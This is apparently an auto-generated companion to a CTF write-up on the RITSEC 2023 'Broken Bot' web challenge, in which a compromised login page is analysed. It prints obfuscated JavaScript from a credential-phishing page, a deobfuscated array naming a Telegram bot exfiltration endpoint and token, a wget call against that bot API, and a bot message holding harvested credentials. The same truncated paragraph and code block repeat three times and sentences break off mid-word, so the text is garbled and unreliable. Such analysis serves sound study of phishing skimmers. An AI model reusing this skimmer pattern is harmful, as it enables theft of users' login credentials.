# Broken Bot

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-060DC064E33527FA`
> Repository: siunam321/CTF-Writeups
> Original path: RITSEC-CTF-2023/Web/Broken-Bot/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/RITSEC-CTF-2023/Web/Broken-Bot/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** RITSEC CTF 2023
**Difficulty:** 

## Description

Made by FM Global A malicious actor was able to compromise RIT's Cloud Storage web portal. Investigate and determine the scope of the compromise. https://brokenbot-web.challenges.ctf.ritsec.club/ NOTE: The flag format is <REDACTED_FLAG>

## Concept

Made by FM Global A malicious actor was able to compromise RIT's Cloud Storage web portal. Investigate and determine the scope of the compromise. https://brokenbot-web.challenges.ctf.ritsec.club/ NOTE: The flag format is <REDACTED_FLAG>

## Objective

Reproduce the documented solution for Broken Bot and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)

## Tools

burpsuite, wget, file, dig

## Phases

### enumeration: Enumeration

Home page: In here, we see there's the RIT's Cloud Storage web portal login page, and the email field has been filled for us. Let's view the source page: Hmm... Since a malicious actor compromised the Cloud Storage web portal, *it's clear that the bad actor did something peculiar to the / page.* Like obfuscated element, weird 1=2. Now, don't click "Sign in" yet, just in case the bad actor did a watering hole attack to the / page. Let's deobfuscate elements via de4js: Deobfuscated: The first elem

Documented artifact:

    var _0x7298 = ["getFullYear", "write"];
    document[_0x7298[1]](new Date()[_0x7298[0]]())

    var A = B;
    
    function B(C, D) {
        var E = F();
        return B = function (Bbb, G) {
            Bbb = Bbb - 0xb7;
            var H = E[Bbb];
            return H;
        }, B(C, D);
    }(function (I, J) {
        var K = B,
            L = I();
        while (!![]) {
            try {
                var M = -parseInt(K(0xe9)) / 0x1 + -parseInt(K(0xda)) / 0x2 + parseInt(K(0xc0)) / 0x3 * (-parseInt(K(0xb8)) / 0x4) + parseInt(K(0xd6)) / 0x5 + -parseInt(K(0xe0)) / 0x6 * (-parseInt(K(0xd5)) / 0x7) + parseInt(K(0xb7)) / 0x8 * (-parseInt(K(0xe3)) / 0x9) + -parseInt(K(0xe1)) / 0xa * (parseInt(K(0xdb)) / 0xb);
                if (M === J) break;
                else L['push'](L['shift']());
            } catch (N) {
                L['push'](L['shift']());
            }
        }
    }(F, 0xa9b1c));
    var elem = $(A(0xb9)),
        elem1 = A(0xde),

**Expected:** [...]
  
[...]
var _0x7298=["\x67\x65\x74\x46\x75\x6C\x6C\x59\x65\x61\x72","\x77\x72\x69\x74\x65"];document[_0x7298[1]]( new Date()[_0x7298[0]]())
   
    var A=B;function B(C,D){var E=F();return B=function(Bbb,G){Bbb=Bbb-0xb7;var H=E[Bbb];return H;},B(C,D);}(function(I,J){var K=B,L=I();while(!![]){try{var M=-parseInt(K(0xe9))/0x1+-parseInt(K(0xda))/0x2+parseInt(K(0xc0))/0x3*(-parseInt(K(0xb8))/0x4)+parseInt(K(0xd6))/0x5+-parseInt(K(0xe0))/0x6*(-parseInt(K(0xd5))/0x7)+parseInt(K(0xb7))/0x8*(-parseInt(K(0xe3))/0x9)+-parseInt(K(0xe1))/0xa*(parseInt(K(0xdb))/0xb);if(M===J)break;else L['push'](L['shift']());}catch(N){L['push'](L['shift']());}}}(F,0xa9b1c));var elem=$(A(0xb9)),elem1=A(0xde),elem2=A(0xd7),e
...
┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023)-[2023.04.01|16:19:19(HKT)]
└> wget https://api.telegram.org/file/bot6055124896:AAFyQlC_8dr1GndB26ji4iV2ol2bPPQ9lq4/profile_photos/file_108.jpg

### enumeration: Enumeration (command 2)

Home page: In here, we see there's the RIT's Cloud Storage web portal login page, and the email field has been filled for us. Let's view the source page: Hmm... Since a malicious actor compromised the Cloud Storage web portal, *it's clear that the bad actor did something peculiar to the / page.* Like obfuscated element, weird 1=2. Now, don't click "Sign in" yet, just in case the bad actor did a watering hole attack to the / page. Let's deobfuscate elements via de4js: Deobfuscated: The first elem

```js
var AC = ['val', '12ZidQyC', '20AFlrCY', 'Email: ', '63792quNVYn', 'substring', 'append', 'Region : ', 'slice', 'body', '139437pXYFEK', '#UserEmail', 'toUpperCase', 'click', 'Useragent : ', 'href', '88GpIPQU', '904cdojGd', '#submit', '#dname', '', '4716964xBODFJ', '3724320KAqSuZ', '5852841790', 'Date Filled : ', '#inputPassword', '380874lxWkrT', '1170928pBbGzs', 'https://api.telegram.org/bot', 'head', '6055124896:AAFyQlC_8dr1GndB26ji4iV2ol2bPPQ9lq4'];
```

**Expected:** [...]
  
[...]
var _0x7298=["\x67\x65\x74\x46\x75\x6C\x6C\x59\x65\x61\x72","\x77\x72\x69\x74\x65"];document[_0x7298[1]]( new Date()[_0x7298[0]]())
   
    var A=B;function B(C,D){var E=F();return B=function(Bbb,G){Bbb=Bbb-0xb7;var H=E[Bbb];return H;},B(C,D);}(function(I,J){var K=B,L=I();while(!![]){try{var M=-parseInt(K(0xe9))/0x1+-parseInt(K(0xda))/0x2+parseInt(K(0xc0))/0x3*(-parseInt(K(0xb8))/0x4)+parseInt(K(0xd6))/0x5+-parseInt(K(0xe0))/0x6*(-parseInt(K(0xd5))/0x7)+parseInt(K(0xb7))/0x8*(-parseInt(K(0xe3))/0x9)+-parseInt(K(0xe1))/0xa*(parseInt(K(0xdb))/0xb);if(M===J)break;else L['push'](L['shift']());}catch(N){L['push'](L['shift']());}}}(F,0xa9b1c));var elem=$(A(0xb9)),elem1=A(0xde),elem2=A(0xd7),e
...
┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023)-[2023.04.01|16:19:19(HKT)]
└> wget https://api.telegram.org/file/bot6055124896:AAFyQlC_8dr1GndB26ji4iV2ol2bPPQ9lq4/profile_photos/file_108.jpg

### enumeration: Enumeration (command 3)

Home page: In here, we see there's the RIT's Cloud Storage web portal login page, and the email field has been filled for us. Let's view the source page: Hmm... Since a malicious actor compromised the Cloud Storage web portal, *it's clear that the bad actor did something peculiar to the / page.* Like obfuscated element, weird 1=2. Now, don't click "Sign in" yet, just in case the bad actor did a watering hole attack to the / page. Let's deobfuscate elements via de4js: Deobfuscated: The first elem

Documented artifact:
{
    "ok": true,
    "result": {
        "message_id": 2357,
        "from": {
            "id": 6055124896,
            "is_bot": true,
            "first_name": "RIT_CTF_Telegram_Bot",
            "username": "rochesterissodamncoldbot"
        },
        "chat": {
            "id": 5852841790,
            "first_name": "Z",
            "username": "l337Hackzor",
            "type": "private"
        },
        "date": 1680334511,
        "text": "***Rit Cloud Storage by Zach A**\n\nEmail: WhiteTeam@rit.edu\nPassword : dafwgawg\nIP Address : [...]\nRegion : [...]\nCity : [...]\nCountry : [...]\nUseragent : Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/111.0.5563.111 Safari/537.36\nFormat : WhiteTeam@rit.edu\nDate Filled : 4/1/2023\nDateSent : 1/28/2023 2:55:30 p.m.",
        "entities": [
            {
                "offset": 41,
                "length": 17,
                "type": "email"
            },

**Expected:** [...]
  
[...]
var _0x7298=["\x67\x65\x74\x46\x75\x6C\x6C\x59\x65\x61\x72","\x77\x72\x69\x74\x65"];document[_0x7298[1]]( new Date()[_0x7298[0]]())
   
    var A=B;function B(C,D){var E=F();return B=function(Bbb,G){Bbb=Bbb-0xb7;var H=E[Bbb];return H;},B(C,D);}(function(I,J){var K=B,L=I();while(!![]){try{var M=-parseInt(K(0xe9))/0x1+-parseInt(K(0xda))/0x2+parseInt(K(0xc0))/0x3*(-parseInt(K(0xb8))/0x4)+parseInt(K(0xd6))/0x5+-parseInt(K(0xe0))/0x6*(-parseInt(K(0xd5))/0x7)+parseInt(K(0xb7))/0x8*(-parseInt(K(0xe3))/0x9)+-parseInt(K(0xe1))/0xa*(parseInt(K(0xdb))/0xb);if(M===J)break;else L['push'](L['shift']());}catch(N){L['push'](L['shift']());}}}(F,0xa9b1c));var elem=$(A(0xb9)),elem1=A(0xde),elem2=A(0xd7),e
...
┌[siunam♥earth]-(~/ctf/RITSEC-CTF-2023)-[2023.04.01|16:19:19(HKT)]
└> wget https://api.telegram.org/file/bot6055124896:AAFyQlC_8dr1GndB26ji4iV2ol2bPPQ9lq4/profile_photos/file_108.jpg

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `RITSEC-CTF-2023/Web/Broken-Bot/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/RITSEC-CTF-2023/Web/Broken-Bot/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
